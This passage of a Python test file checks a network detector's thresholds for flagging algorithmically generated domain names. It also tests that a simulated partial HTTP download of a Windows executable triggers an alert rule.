    monkeypatch.setattr(config, "DGA_MIN_LABEL_LENGTH", len(label) + 1)
    assert not looks_generated(label)
    monkeypatch.setattr(config, "DGA_MIN_LABEL_LENGTH", len(label))
    switches = 6  # x|3|k|9|q z|7|w
    monkeypatch.setattr(config, "DGA_ENTROPY_THRESHOLD", 9.0)
    monkeypatch.setattr(config, "DGA_MIN_DIGIT_SWITCHES", switches)
    assert looks_generated(label)
    monkeypatch.setattr(config, "DGA_MIN_DIGIT_SWITCHES", switches + 1)
    assert not looks_generated(label)


def test_partial_content_download_is_seen():
    ask = HttpMessage(False, method="GET", target="/a.exe", host="site.com")
    answer = HttpMessage(True, status=206, content_length=5000, body_magic=b"MZ\x90\x00\x03\x00\x00\x00")
    packets = [
        _packet(0, CLIENT, 40000, OUTSIDE, 80, "PA", app=ask),
        _packet(1, OUTSIDE, 80, CLIENT, 40000, "PA", app=answer),
    ]
    assert _found(packets, "SEC-EXE-DOWNLOAD-001")
